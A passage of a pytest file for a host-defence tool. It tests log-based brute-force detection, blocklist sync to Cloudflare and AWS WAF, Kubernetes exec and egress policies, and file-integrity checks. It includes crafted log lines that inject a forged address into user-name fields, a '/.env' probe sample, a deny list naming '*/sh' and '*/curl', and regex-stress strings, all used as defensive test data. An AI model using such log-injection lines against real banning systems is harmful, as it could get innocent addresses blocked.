    "web-sensitive": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 0',
}


def _address(sc, match):
    """The address a pattern read from a line ("by-key": it is looked up from an earlier line instead)."""
    return match.group("ip").replace("::ffff:", "") if "ip" in sc.compiled.groupindex else "by-key"


def test_every_scenario_has_a_matching_sample():
    all_ids = {sc.id for p in PACKS.values() for sc in p.scenarios}
    assert all_ids == set(SAMPLES)
    for pack in PACKS.values():
        for sc in pack.scenarios:
            m = sc.compiled.search(SAMPLES[sc.id])
            assert m and _address(sc, m) in ("203.0.113.7", "by-key"), sc.id
            assert not sc.hint or sc.hint in SAMPLES[sc.id], sc.id


def test_dovecot_24_password_lines():
    """Dovecot 2.4 writes "auth(<name>,<address>,sasl:<mech>)<session>: <passdb>: <reason>" (2.3: "passwd-file(...)")."""
    sc = next(sc for p in PACKS.values() for sc in p.scenarios if sc.id == "mail-dovecot-passdb")
    good = ["Dec 23 22:49:10 auth: Info: auth(bob,203.0.113.7,sasl:plain)<AbC+/=>: passwd-file: Password mismatch",
            "Dec 23 22:49:10 auth-worker(123): Info: auth-worker(x,203.0.113.7,sasl:login)<123><Ab>: request [4]: pam: "
            "unknown user",
            "Dec 23 22:49:10 auth: Info: auth(?,203.0.113.7,sasl:plain,master)<Ab>: passwd-file: unknown user",
            # as Dovecot 2.4.2 really writes it to log_path
            "Dec 23 23:34:47 auth(bob,203.0.113.7,sasl:plain)<xYoPiVVj4Ix/AAAB>: Info: passwd-file: Password mismatch",
            "Dec 23 23:34:47 mx dovecot: auth(bob,203.0.113.7,sasl:plain)<xYoPiVVj4Ix/AAAB>: passwd-file: Password mismatch"]
    for line in good:
        m = sc.compiled.search(line)
        assert m and _address(sc, m) == "203.0.113.7", line
    crafted = ["Dec 23 22:49:10 auth: Info: auth(x,8.8.8.8): unknown user,203.0.113.7,sasl:plain)<A>: passwd-file: x",
               "Dec 23 22:49:10 auth: Info: auth(x,8.8.8.8,sasl:plain)<A>: passwd-file: unknown user (203.0.113.7)",
               "Dec 23 22:49:10 auth: Info: auth(x,8.8.8.8,<,203.0.113.7,sasl:plain)<A>: passwd-file: unknown user",
               # Dovecot 2.4.2, real lines for the crafted names
               "Dec 23 23:34:55 auth(x,8.8.8.8,<,203.0.113.7,sasl:plain)<cJ3IiVVjzIV/AAAB>: Info: passwd-file: unknown user",
               "Dec 23 23:34:41 auth(?,203.0.113.7,sasl:plain)<6OPwiFVj3ox/AAAB>: Info: Username character disallowed by "
               "auth_username_chars: 0x2c (username: x,8.8.8.8,<)"]
    for line in crafted:
        m = sc.compiled.search(line)
        assert m is None or _address(sc, m) not in ("8.8.8.8",), line
        assert m is None, line


def test_scenario_thresholds_cooldown_and_allowlist(tmp_path):
    now = [1000.0]
    reports = []
    cfg = ScenariosConfig(enabled=True, packs=["mail"])
    eng = ScenarioEngine(lambda: cfg, lambda ip, sc, line, n: reports.append((ip, sc.id, n)),
                         is_allowed=lambda ip: ip == "192.0.2.1", clock=lambda: now[0], root=str(tmp_path))
    scs = eng.packs[0].scenarios
    line = SAMPLES["mail-smtp-auth"]
    for _ in range(4):
        eng.feed(line, scs)
    assert reports == []
    eng.feed(line, scs)
    assert reports == [("203.0.113.7", "mail-smtp-auth", 5)]
    for _ in range(6):
        eng.feed(line, scs)  # cooldown: no repeat report within the window
    assert len(reports) == 1
    now[0] += 10_000
    for _ in range(5):
        eng.feed(line.replace("203.0.113.7", "192.0.2.1"), scs)
    assert len(reports) == 1  # allowlisted
    for i in range(5):
        now[0] += 200  # spread out beyond the 600 s window -> never 5 within it
        eng.feed(line.replace("203.0.113.7", "198.51.100.3"), scs)
    assert len(reports) == 1


def test_scenario_detection_custom_and_tailing(tmp_path):
    (tmp_path / "etc/postfix").mkdir(parents=True)
    (tmp_path / "etc/postfix/main.cf").write_text("")
    (tmp_path / "var/log").mkdir(parents=True)
    log = tmp_path / "var/log/mail.log"
    log.write_text("")
    assert detect_packs(str(tmp_path)) == ["mail"]
    custom = tmp_path / "myapp.json"
    custom.write_text(json.dumps({"logs": [str(tmp_path / "app.log")], "scenarios": [
        {"id": "myapp-login", "regex": r"login failed from (?P<ip>[0-9.]+)", "threshold": 2, "window": 60,
         "score": 88, "reason": "myapp brute force"}]}))
    (tmp_path / "app.log").write_text("")
    reports = []
    cfg = ScenariosConfig(enabled=True, packs=["auto", "nonsense"], custom=[str(custom)])
    eng = ScenarioEngine(lambda: cfg, lambda ip, sc, line, n: reports.append((ip, sc.id)), root=str(tmp_path))
    assert [p.name for p in eng.packs] == ["mail", "custom:myapp.json"] and "nonsense" in eng.errors[0]
    eng._refresh_tailers()
    for t in eng._tailers.values():
        t.poll_once()
    with open(log, "a") as fh:
        fh.write((SAMPLES["mail-smtp-auth"] + "\n") * 5)
    with open(tmp_path / "app.log", "a") as fh:
        fh.write("login failed from 198.51.100.4\n" * 2)
    for t in eng._tailers.values():
        t.poll_once()
    assert sorted(reports) == [("198.51.100.4", "myapp-login"), ("203.0.113.7", "mail-smtp-auth")]
    st = eng.status()
    assert st["reports"] == 2 and st["packs"][0]["logs"] == [str(log)]
    eng.stop()


# ----------------------------------------------------------------------------- edge
def test_sigv4_aws_test_vector():
    h = sigv4_headers("GET", "https://example.amazonaws.com/", b"", {}, access_key="AKIDEXAMPLE",
                      secret_key="wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY", region="us-east-1", service="service",
                      now=datetime.datetime(2015, 8, 30, 12, 36, tzinfo=datetime.timezone.utc))
    assert h["Authorization"] == ("AWS4-HMAC-SHA256 Credential=AKIDEXAMPLE/20150830/us-east-1/service/aws4_request, "
                                  "SignedHeaders=host;x-amz-date, Signature="
                                  "5fa00fa31553b73ebf1942676e86291e8372ff2a2260956d9b8aae1d763fbf31")


class FakeCF:
    def __init__(self):
        self.items = {"i1": "198.51.100.9", "i2": "203.0.113.1"}
        self.calls = []

    def __call__(self, method, url, headers, body):
        self.calls.append((method, url, headers.get("Authorization")))
        if method == "GET":
            return 200, json.dumps({"success": True, "result": [{"id": k, "ip": v} for k, v in self.items.items()],
                                    "result_info": {"cursors": {}}}).encode()
        doc = json.loads(body)
        if method == "POST":
            for it in doc:
                self.items[f"n{len(self.items)}"] = it["ip"]
        if method == "DELETE":
            for it in doc["items"]:
                del self.items[it["id"]]
        return 200, b'{"success": true, "result": {"operation_id": "x"}}'


def test_cloudflare_sync():
    fake = FakeCF()
    cf = Cloudflare("acct", "list1", "tok", request=fake)
    res = cf.sync({"203.0.113.1": "a", "2001:db8:1:2::5": "b", "192.0.2.10": "c"})
    assert res == {"added": 2, "removed": 1, "total": 3}
    assert sorted(fake.items.values()) == ["192.0.2.10", "2001:db8:1:2::/64", "203.0.113.1"]
    assert fake.calls[0][2] == "Bearer tok" and "/accounts/acct/rules/lists/list1/items" in fake.calls[0][1]


def test_aws_waf_sync_keeps_foreign_entries():
    sets = {"blocked-v4": {"Addresses": ["192.0.2.0/24", "198.51.100.9/32"], "lock": "L1"}}
    seen = []

    def fake(method, url, headers, body):
        doc = json.loads(body)
        seen.append((headers["X-Amz-Target"], headers["Authorization"][:30]))
        assert url == "https://wafv2.eu-west-1.amazonaws.com/"
        s = sets[doc["Name"]]
        if headers["X-Amz-Target"].endswith("GetIPSet"):
            return 200, json.dumps({"IPSet": {"Addresses": s["Addresses"]}, "LockToken": s["lock"]}).encode()
        assert doc["LockToken"] == "L1"
        s["Addresses"] = doc["Addresses"]
        return 200, b'{"NextLockToken": "L2"}'
    state = {"4": ["198.51.100.9/32"]}  # pushed by us last time
    waf = AwsWaf("eu-west-1", "REGIONAL", "blocked-v4/abc-123", "", ("AKID", "SECRET", None), state, request=fake)
    res = waf.sync({"203.0.113.4": "x", "2001:db8::1": "v6 ignored without a v6 set"})
    assert sets["blocked-v4"]["Addresses"] == ["192.0.2.0/24", "203.0.113.4/32"]  # foreign kept, ours replaced
    assert res == {"added": 1, "removed": 1, "total": 1} and state["4"] == ["203.0.113.4/32"]
    assert seen[0][0] == "AWSWAF_20190729.GetIPSet" and seen[0][1].startswith("AWS4-HMAC-SHA256 Credential=AK")


def test_webhook_signature_and_edge_desired():
    got = []
    wh = Webhook("https://hooks.example/pa", "s3cret", {}, request=lambda m, u, h, b: got.append((h, b)) or (200, b""))
    wh.sync({"203.0.113.4": "port.authority: sqli"})
    headers, body = got[0]
    assert headers["X-PA-Signature"] == "sha256=" + hmac.new(b"s3cret", body, hashlib.sha256).hexdigest()
    assert json.loads(body)["add"] == [{"ip": "203.0.113.4", "reason": "port.authority: sqli"}]
    assert wh.sync({"203.0.113.4": "x"})["added"] == 0 and len(got) == 1  # unchanged -> no call

    bans = [SimpleNamespace(ip="203.0.113.4", score=95, added_by="engine:nfqueue", added_at=2, reason="sqli"),
            SimpleNamespace(ip="203.0.113.5", score=60, added_by="engine:weblog", added_at=3, reason="low"),
            SimpleNamespace(ip="203.0.113.6", score=0, added_by="alice", added_at=4, reason="manual"),
            SimpleNamespace(ip="10.0.0.5", score=99, added_by="engine:nfqueue", added_at=5, reason="internal")]
    lists = SimpleNamespace(bans=lambda: bans, entries=lambda k: [SimpleNamespace(network="198.51.100.0/24",
                                                                                  added_at=1, comment="bad net")],
                            is_allowed=lambda ip: False)
    ep = EdgePusher(lambda: EdgeConfig(enabled=True, providers=["webhook"], webhook_url="https://hooks.example/pa"),
                    lists, lambda name: None)
    assert set(ep.desired()) == {"203.0.113.4", "203.0.113.6", "198.51.100.0/24"}
    with pytest.raises(ConfigError):
        EdgeConfig(providers=["akamai"])
    with pytest.raises(ConfigError):
        EdgeConfig(aws_ipset_v4="no-id")


def test_edge_sync_masks_secrets_in_errors():
    lists = SimpleNamespace(bans=lambda: [], entries=lambda k: [], is_allowed=lambda ip: False)

    def boom(method, url, headers, body):
        from port_authority.edge import EdgeError
        raise EdgeError("failed with token TOPSECRET in it")
    ep = EdgePusher(lambda: EdgeConfig(enabled=True, providers=["cloudflare"], cloudflare_account_id="a",
                                       cloudflare_list_id="b"), lists,
                    lambda n: "TOPSECRET" if n == "cloudflare_api_token" else None, request=boom)
    st = ep.sync()
    assert st["results"]["cloudflare"]["ok"] is False and "TOPSECRET" not in json.dumps(st)


# ----------------------------------------------------------------------------- Kubernetes policies
POLICY = {"metadata": {"namespace": "shop", "name": "lockdown"},
          "spec": {"podSelector": {"matchLabels": {"app": "checkout"},
                                   "matchExpressions": [{"key": "tier", "operator": "In", "values": ["web"]}]},
                   "exec": {"deny": ["*/sh", "*/curl"], "action": "kill"},
                   "egress": {"allow": ["10.0.0.0/8", "0.0.0.0/0:443"], "action": "block"},
                   "memory": {"blockExecmem": True, "blockInject": True}}}
UID = "1b4e28ba-2fa1-11d2-883f-0016d3cca427"


def _controller(tmp_path, mode="enforce"):
    proc = tmp_path / "proc"
    (proc / "4242").mkdir(parents=True)
    (proc / "4242" / "cgroup").write_text(
        f"0::/kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod{UID.replace('-', '_')}.slice/cri-x.scope\n")
    (proc / "4243").mkdir()
    (proc / "4243" / "cgroup").write_text("0::/system.slice/sshd.service\n")
    pods = SimpleNamespace(by_uid={UID: {"namespace": "shop", "name": "checkout-7d9f", "labels": {"app": "checkout",
                                                                                                    "tier": "web"},
                                         "workload": "Deployment checkout", "ips": ["10.244.1.7"]}},
                           fetch_json=lambda path: {"items": [POLICY]})
    reports, killed, scripts = [], [], []

    def nft(script):
        scripts.append(script)
        if script == "list":
            n = 3 if len(scripts) > 2 else 0
            return json.dumps({"nftables": [{"rule": {"comment": "pa:shop/checkout-7d9f:lockdown",
                                                      "expr": [{"counter": {"packets": n, "bytes": 1}},
                                                               {"drop": None}]}}]})
        return ""
    pc = PolicyController(lambda: SimpleNamespace(refresh=60), pods, lambda *a: reports.append(a), lambda: mode,
                          nft=nft, proc_root=str(proc), kill=lambda pid, sig: killed.append((pid, sig)))
    return pc, reports, killed, scripts


def test_k8s_selector_and_policy_parsing():
    assert selector_matches({}, {"a": "b"})
    assert not selector_matches({"matchExpressions": [{"key": "x", "operator": "Exists"}]}, {})
    assert selector_matches({"matchExpressions": [{"key": "x", "operator": "NotIn", "values": ["1"]}]}, {"x": "2"})
    p = Policy(POLICY)
    assert p.exec_violation("/bin/sh") == "denied" and p.exec_violation("/usr/bin/node") is None
    assert [(str(n), port) for n, port in p.egress] == [("10.0.0.0/8", None), ("0.0.0.0/0", 443)]
    p2 = Policy({"metadata": {"namespace": "a", "name": "b"}, "spec": {"exec": {"allow": ["/app/*"]}}})
    assert p2.exec_violation("/bin/ls") == "not in the allow list" and p2.egress is None


def test_k8s_policy_exec_kill_memory_flags_and_egress(tmp_path):
    from port_authority.sensors.ebpf import F_BLOCK_EXECMEM, F_BLOCK_INJECT
    from port_authority.sensors.runtime import ProcInfo
    pc, reports, killed, scripts = _controller(tmp_path)
    assert pod_uid_of(4242, pc.proc_root) == UID and pod_uid_of(4243, pc.proc_root) is None
    pc.refresh()
    rules = scripts[0]
    assert "table inet port_authority_k8s" in rules and "delete table inet port_authority_k8s" in rules
    assert "ip saddr 10.244.1.7 ip daddr 10.0.0.0/8 accept" in rules
    assert "ip saddr 10.244.1.7 ip daddr 0.0.0.0/0 meta l4proto { tcp, udp } th dport 443 accept" in rules
    assert 'ip saddr 10.244.1.7 counter drop comment "pa:shop/checkout-7d9f:lockdown"' in rules
    # exec: entrypoint exempt, shell killed, process outside any pod ignored
    pc.on_exec(ProcInfo(pid=4242, comm="sh", exe="/bin/sh"), ProcInfo(pid=1, comm="runc:[2:INIT]"))
    assert not killed
    pc.on_exec(ProcInfo(pid=4242, comm="sh", exe="/bin/sh", cmdline="sh -c id"), ProcInfo(pid=9, comm="node"))
    assert killed == [(4242, 9)] and "KILLED denied exec in pod shop/checkout-7d9f" in reports[-1][2][0]
    pc.on_exec(ProcInfo(pid=4243, comm="sh", exe="/bin/sh"), ProcInfo(pid=9, comm="sshd"))
    assert len(reports) == 1
    assert pc.ebpf_flags(4242) & (F_BLOCK_EXECMEM | F_BLOCK_INJECT) == F_BLOCK_EXECMEM | F_BLOCK_INJECT
    assert pc.ebpf_flags(4243) == 0
    pc.refresh()  # counters went 0 -> 3: reported
    assert "BLOCKED egress outside the allowlist" in reports[-1][2][0] and "3 new connection" in reports[-1][2][0]
    st = pc.status()
    assert st["policies"][0]["pods"] == 1 and st["killed"] == 1


def test_k8s_policy_monitor_mode_never_kills_or_drops(tmp_path):
    from port_authority.sensors.runtime import ProcInfo
    pc, reports, killed, scripts = _controller(tmp_path, mode="monitor")
    pc.refresh()
    assert "counter drop" not in scripts[0] and 'counter comment "pa:shop' in scripts[0]
    pc.on_exec(ProcInfo(pid=4242, comm="curl", exe="/usr/bin/curl"), ProcInfo(pid=9, comm="node"))
    assert not killed and reports[-1][2][0].startswith("denied exec")


# ----------------------------------------------------------------------------- config
def test_new_config_sections_defaults_and_validation():
    c = Config()
    assert not (c.crs.enabled or c.api.enabled or c.edge.enabled)
    # local, detection-only features are on by default; quarantine is not
    assert c.fim.enabled and c.malware.enabled and c.scenarios.enabled and not c.malware.quarantine
    assert c.compliance.assessment and c.fim.scan_interval == 6 * 3600 and not c.kubernetes.policies
    with pytest.raises(ConfigError):
        Config(fim={"scan_interval": "1m"})
    with pytest.raises(ConfigError):
        Config(compliance={"frameworks": ["fedramp"]})
    with pytest.raises(ConfigError):
        Config(edge={"webhook_url": "http://insecure"})
    with pytest.raises(ConfigError):
        Config(api={"nonsense": 1})


def test_cli_renderers_and_parser(tmp_path):
    from port_authority import cli_protect as c
    from port_authority.cli import build_parser
    assert "136 CRS rules" in c.render_crs({"loaded": 136, "paranoia_level": 1, "source": "x", "enabled": True,
                                            "skipped": {"variable TX": 16}})
    assert "no OWASP CRS rules" in c.render_crs({"loaded": 0})
    assert "baseline created" in c.render_fim({"files": 10, "changes": 0, "baseline_created": True, "seconds": 0.1})
    assert "files in the baseline" in c.render_fim({"enabled": True, "baseline_files": 3, "last_scan": None,
                                                    "realtime": True, "watches": 2, "alerts": 1,
                                                    "recent": [{"ts": 1, "score": 90, "reasons": ["x"]}]})
    out = c.render_findings({"files_checked": 2, "seconds": 0.1, "findings": [
        {"score": 95, "path": "/var/www/a.php", "reasons": ["PHP web shell"], "quarantined": "1-ab"}]})
    assert "quarantined 1-ab" in out
    assert "FAIL" in c.render_assessment(assess(Host(_host_root(tmp_path), router=False)) | {
        "checks": [{"id": "X", "title": "t", "status": "fail", "evidence": "e", "remediation": "r"}]})
    assert "T1190" in c.render_attack({"days": 7, "techniques": [{"id": "T1190", "name": "n", "tactic": "t",
                                                                  "events": 3}]})
    assert "NO" in c.render_discovered([{"method": "GET", "path": "/x", "count": 1, "documented": False,
                                         "query_params": [], "status": {}, "last_seen": None}])
    assert "ERROR" in c.render_edge({"enabled": True, "providers": ["cloudflare"], "pending": 1,
                                     "results": {"cloudflare": {"ok": False, "error": "x"}}})
    p = build_parser()
    for argv in (["crs", "import", "/tmp/x"], ["fim", "scan", "--deep"], ["malware", "restore", "1-ab"],
                 ["compliance", "report", "-o", "r.html", "--framework", "hipaa"], ["api", "discovered", "--shadow"],
                 ["scenarios", "detect"], ["edge", "sync"], ["attack", "--days", "3"], ["rules", "import-crs", "/x"],
                 ["events", "--technique", "T1190"], ["proxy", "snippet"], ["k8s-policies"]):
        assert p.parse_args(argv).func


def test_fim_scheduled_rehash_catches_tampering_with_restored_timestamps(tmp_path):
    fim, root, reports = _fim(tmp_path, rehash_paths=[str(tmp_path / "watched" / "app.conf")], rehash_interval="24h")
    suid, plain = root / "suidtool", root / "tool"
    suid.write_text("#!/bin/sh\n")
    os.chmod(suid, 0o4755)
    now = [1_000_000.0]
    fim.clock = lambda: now[0]
    assert fim.scan()["baseline_created"]

    def tamper():
        # the state after "change the file, then put size, mtime and ctime back": only the content differs
        for p in (suid, plain, root / "app.conf"):
            fim.baseline[str(p)][0] = "0" * 64
    tamper()
    now[0] += 3600
    res = fim.scan()
    assert res["rehashed"] == 0 and res["changes"] == 0 and not reports     # not due: metadata is trusted
    tamper()
    now[0] += 24 * 3600
    res = fim.scan()
    assert res["rehashed"] == 2 and res["changes"] == 2                     # setuid file + listed path, not "tool"
    by = {os.path.basename(p): (s, r) for p, s, r in reports}
    assert set(by) == {"suidtool", "app.conf"}
    assert by["suidtool"][0] >= 90 and "restored the timestamps" in by["suidtool"][1][0]
    reports.clear()
    now[0] += 3600
    assert fim.scan()["rehashed"] == 0                                      # next one in 24h
    tamper()
    assert fim.scan(deep=True)["changes"] == 3 and len(reports) == 3        # a manual deep scan covers every file

    off, root2, reports2 = _fim(tmp_path / "b", rehash_interval=0)
    off.clock = lambda: now[0]
    off.scan()
    now[0] += 10 * 86400
    assert off.scan()["rehashed"] == 0
    from port_authority.config import ConfigError
    with pytest.raises(ConfigError):
        FimConfig(rehash_interval="5m")


def test_crs_chain_with_an_unreadable_link_is_dropped_whole_and_does_not_swallow_the_next_rule():
    """A chain is an AND. If one link cannot be read, keeping the rest makes a rule that matches more than its
    authors wrote; and without ending the chain there, the next rule became one more link of it."""
    from port_authority.crs import translate
    conf = """
SecRule REQUEST_METHOD "@streq POST" "id:990001,phase:2,block,msg:'chained',severity:'CRITICAL',tag:'paranoia-level/1',chain"
    SecRule ARGS
SecRule ARGS "@rx evilpattern" "id:990002,phase:2,block,msg:'plain rule',severity:'CRITICAL',tag:'paranoia-level/1'"
SecRule ARGS "@validateByteRange 1-x" "id:990003,phase:2,block,msg:'bad range',severity:'CRITICAL',tag:'paranoia-level/1'"
SecRule ARGS "@rx another" "id:990004,phase:2,block,msg:'after it',severity:'CRITICAL',tag:'paranoia-level/1'"
"""
    rules, skipped = translate({"REQUEST-999-TEST.conf": conf}, {})
    assert [r.id for r in rules] == [990002, 990004]
    assert len(rules[0].conds) == 1 and skipped["chain link: short rule"] == 1
    assert any(k.startswith("operator argument") for k in skipped)


def test_only_failures_that_need_an_answer_from_the_client_prove_a_udp_source():
    """A first packet over UDP can claim any address. What it produces in the log (a handshake that never
    completes, an IKE request nobody has a config for) must not be taken as that address attacking."""
    by_id = {sc.id: sc for p in PACKS.values() for sc in p.scenarios}
    assert {i for i, sc in by_id.items() if not sc.proven} == {"vpn-openvpn-handshake", "vpn-ike-noconfig", "vpn-ike-auth"}
    # the handshake-failure line no longer counts towards the scenario that may ban
    assert not by_id["vpn-openvpn-tls"].compiled.search(SAMPLES["vpn-openvpn-handshake"])


def test_custom_scenarios_can_say_that_their_log_does_not_prove_the_source(tmp_path):
    from port_authority.scenarios import load_custom
    f = tmp_path / "sip.json"
    f.write_text(json.dumps({"logs": ["/var/log/asterisk/messages"], "scenarios": [
        {"id": "sip-register", "regex": r"Registration from .* failed for '(?P<ip>[0-9.]+)", "source_proven": False},
        {"id": "sip-other", "regex": r"other (?P<ip>[0-9.]+)"}]}))
    assert [sc.proven for sc in load_custom(str(f)).scenarios] == [False, True]
    f.write_text(json.dumps({"scenarios": [{"id": "x", "regex": r"(?P<ip>[0-9.]+)", "source_proven": "no"}]}))
    with pytest.raises(ValueError, match="source_proven"):
        load_custom(str(f))


def test_scenarios_count_an_ipv6_customer_as_one_source(tmp_path):
    from port_authority.lists import ListManager
    lists = ListManager()
    lists.ipv6_ban_prefix = 64
    reports = []
    cfg = ScenariosConfig(enabled=True, packs=["mail"])
    eng = ScenarioEngine(lambda: cfg, lambda ip, sc, line, n: reports.append((ip, sc.id, n)), root=str(tmp_path),
                         group=lists.source_key)
    scs = eng.packs[0].scenarios
    for i in range(5):                                         # five failures, each from another address of one /64
        eng.feed(SAMPLES["mail-smtp-auth"].replace("203.0.113.7", f"2001:db8:9:9::{i + 1:x}"), scs)
    assert reports == [("2001:db8:9:9::5", "mail-smtp-auth", 5)]
    for i in range(4):                                         # another /64 has its own count
        eng.feed(SAMPLES["mail-smtp-auth"].replace("203.0.113.7", f"2001:db8:9:a::{i + 1:x}"), scs)
    assert len(reports) == 1


# Lines a remote client can cause, with an address of its choosing (8.8.8.8) placed where the old patterns
# looked. The client itself connects from 203.0.113.7. Each must give that address or nothing at all.
INJECTED = {
    "mail-exim-auth": ["2026-12-10 10:00:00 plain_login authenticator failed for ([8.8.8.8]) [203.0.113.7]: 535 Incorrect "
                       "authentication data (set_id=a)",
                       "2026-12-10 10:00:00 plain_login authenticator failed for (x) [203.0.113.7]: 535 Incorrect authentication "
                       "data (set_id=plain_login authenticator failed for (x) [8.8.8.8]: 535 )"],
    "mail-smtp-auth": ['Dec 10 10:00:00 mx postfix/smtpd[9]: NOQUEUE: reject: RCPT from unknown[203.0.113.7]: 554 5.7.1 denied; '
                       'from=<"warning: x[8.8.8.8]: SASL LOGIN authentication failed"@a.example> to=<b@c.example> proto=ESMTP',
                       "Dec 10 10:00:00 mx dovecot: imap-login: Disconnected (auth failed, 1 attempts): user=<postfix/smtpd[1]: "
                       "warning: x[8.8.8.8]: SASL LOGIN authentication failed>, rip=203.0.113.7, lip=10.0.0.1"],
    "mail-imap-auth": ["Dec 10 10:00:00 mx dovecot: imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<x>, "
                       "rip=8.8.8.8, >, method=PLAIN, rip=203.0.113.7, lip=10.0.0.1, TLS",
                       'Dec 10 10:00:00 mx postfix/smtpd[9]: NOQUEUE: reject: RCPT from unknown[203.0.113.7]: 554; from=<"imap-login: '  # noqa: E501
                       'Disconnected (auth failed, 9 attempts): rip=8.8.8.8"@a.example>'],
    "mail-dovecot-passdb": ["Dec 10 10:00:00 mx dovecot: auth: passwd-file(x,8.8.8.8,203.0.113.7): unknown user",
                            "Dec 10 10:00:00 mx dovecot: auth: passwd-file(x,8.8.8.8,<,203.0.113.7,<AAAB>): unknown user",
                            "Dec 12 20:27:05 auth: Info: plain(?,203.0.113.7,<NKFG7G5iwuF/AAAB>): Username character disallowed "
                            "by auth_username_chars: 0x2c (username: x,8.8.8.8): unknown user)",
                            "Dec 12 20:27:05 auth: Info: plain(?,203.0.113.7,<NKFG7G5iwuF/AAAB>): Username character disallowed "
                            "by auth_username_chars: 0x2c (username: x,8.8.8.8): pam_authenticate() failed: Authentication failure "  # noqa: E501
                            "(Password mismatch?)",
                            "Dec 10 10:00:00 mx dovecot: auth: passwd-file(x,8.8.8.8): unknown user,203.0.113.7): unknown user"],
    "databases-mysql-auth": ["2026-12-10T10:00:00.000000Z 12 [Note] Access denied for user 'x'@'8.8.8.8'@'203.0.113.7' "
                             "(using password: YES)",
                             "2026-12-10T10:00:00.000000Z 12 [Note] Access denied for user 'x'@'8.8.8.8' (using password: YES)"
                             "'@'203.0.113.7' (using password: YES)"],
    "databases-pg-conn": ['2026-12-10 10:00:00.123 UTC [1234] LOG:  connection received: host=8.8.8.8 port=1@postgres FATAL:  '
                          'password authentication failed for user "LOG:  connection received: host=8.8.8.8 port=1"',
                          '2026-12-10 10:00:00.123 UTC [1234] x@postgres LOG:  connection authorized: user=x database=postgres '
                          'application_name=LOG:  connection received: host=8.8.8.8 port=1'],
    "databases-pg-auth": ['2026-12-10 10:00:00.123 UTC [1234] 8.8.8.8 x@postgres FATAL:  password authentication failed for '
                          'user "8.8.8.8 x"',
                          '2026-12-10 10:00:00.123 UTC [1234] 8.8.8.8(1) [1] x@db FATAL:  password authentication failed for '
                          'user "8.8.8.8(1) [1] x"',
                          '2026-12-10 10:00:00.123 UTC 203.0.113.7(5432) [1234] 8.8.8.8 [1] x@db FATAL:  password authentication '
                          'failed for user "8.8.8.8 [1] x"'],
    "ftp-vsftpd": ['Tue Dec 10 10:00:00 2026 [pid 3] [x] FAIL LOGIN: Client "8.8.8.8"] FAIL LOGIN: Client "203.0.113.7"'],
    "ftp-proftpd": ['Tue Dec 10 10:00:00 2026 [pid 3] [x[8.8.8.8]) no such user] FAIL LOGIN: Client "203.0.113.7"',
                    "Dec 10 10:00:00 host proftpd[1]: host (c[203.0.113.7]) - USER x (y[8.8.8.8]): no such user found"],
    "grafana-login-bf": ['logger=context t=2026-12-10T10:00:00Z level=info msg="Request Completed" method=GET path="/Invalid '
                         'username or password remote_addr=8.8.8.8" status=404 remote_addr=203.0.113.7',
                         'logger=context t=2026-12-10T10:00:00Z level=info msg="Invalid username or password" uname="a b=c '
                         'remote_addr=8.8.8.8 d=e" remote_addr=203.0.113.7',
                         'logger=context level=info msg="Request Completed" path="/x msg=\\"Invalid username or password\\" '
                         'remote_addr=8.8.8.8 " status=404 remote_addr=203.0.113.7'],
    "gitea-login-bf": ["2026/12/10 10:00:00 ...auth.go:1:SignInPost() [I] Failed authentication attempt for x from 8.8.8.8 "
                       "from 203.0.113.7:5000: user does not exist [uid: 0, name: x from 8.8.8.8]",
                       "2026/12/10 10:00:00 ...auth.go:1:SignInPost() [I] Failed authentication attempt for x from 8.8.8.8:1: "
                       "[uid: 0, name: x from 203.0.113.7:5000: user does not exist [uid: 0, name: x from 8.8.8.8:1: [uid: 0, "
                       "name: x]",
                       "2026/12/10 10:00:00 ...auth.go:1:SignInPost() [I] Failed authentication attempt for x from 8.8.8.8:1: "
                       "user does not exist [uid: 0, name: x] from 203.0.113.7:5000: user does not exist [uid: 0, name: x from "
                       "8.8.8.8:1: user does not exist [uid: 0, name: x]]"],
    "phpmyadmin-denied": ["Dec 10 10:00:00 web phpMyAdmin[9]: user denied: x (a) from 8.8.8.8 (mysql-denied) from 203.0.113.7"],
    "nextcloud-login-bf": ['{"reqId":"a","level":2,"time":"2026-12-10T10:00:00+00:00","remoteAddr":"203.0.113.7","user":"--",'
                           '"app":"core","method":"POST","url":"/login","message":"Login failed: x (Remote IP: 8.8.8.8) '
                           '(Remote IP: 203.0.113.7)"}',
                           '{"reqId":"a","level":2,"time":"t","remoteAddr":"203.0.113.7","user":"--","message":"Login failed: '
                           '\\"remoteAddr\\":\\"8.8.8.8\\" (Remote IP: 203.0.113.7)"}'],
    "vpn-ike-auth": ["Dec 10 10:00:00 gw charon: 11[IKE] authentication of 'x' failed 8.8.8.8[500]' with pre-shared key failed",
                     "Dec 10 10:00:00 gw charon: 11[CFG] looking for peer configs matching 10.0.0.1[%any]...203.0.113.7[received "
                     "AUTHENTICATION_FAILED notify error from 8.8.8.8[500]]"],
    "vpn-ike-noconfig": ["Dec 10 10:00:00 gw charon: 11[CFG] looking for peer configs matching 10.0.0.1[%any]...203.0.113.7[no "
                         "IKE config found for 1.1.1.1...8.8.8.8]"],
    "vpn-openvpn-tls": ["2026-12-10 10:00:00 203.0.113.7:51234 peer info: IV_GUI_VER=x 8.8.8.8:1 TLS Auth Error: Auth "
                        "Username/Password verification failed",
                        "Dec 10 10:00:00 gw ovpn-server[5]: 203.0.113.7:51234 VERIFY ERROR: depth=0, CN=x 8.8.8.8:1 AUTH_FAILED"],
}


def test_a_client_cannot_name_somebody_else_in_a_service_log():
    """Every pack reads the address from where only the service writes. Before, a user name, a HELO name or
    a URL that contained "... from 8.8.8.8" (in each service's own wording) was counted against 8.8.8.8."""
    for pack in PACKS.values():
        for line in [x for lines in INJECTED.values() for x in lines]:    # every crafted line against every pattern
            for sc in pack.scenarios:                                     # of every pack: no cross-talk either
                m = sc.compiled.search(line)
                assert m is None or _address(sc, m) in ("203.0.113.7", "by-key"), (sc.id, line, m.group("ip"))
                first = sc.linked.search(line) if sc.linked is not None else None
                assert first is None or first.group("ip") == "203.0.113.7", (sc.id, line)
    assert set(INJECTED) <= {sc.id for p in PACKS.values() for sc in p.scenarios}


def test_scenario_patterns_stay_fast_on_hostile_lines():
    import time as _time
    hostile = [
        'logger=x ' + 'a="b c" ' * 2000 + 'msg="Invalid username or password" ' + 'k=v ' * 2000 + 'remote_addr=',
        'logger=x msg="Invalid username or password' + '\\"' * 5000,
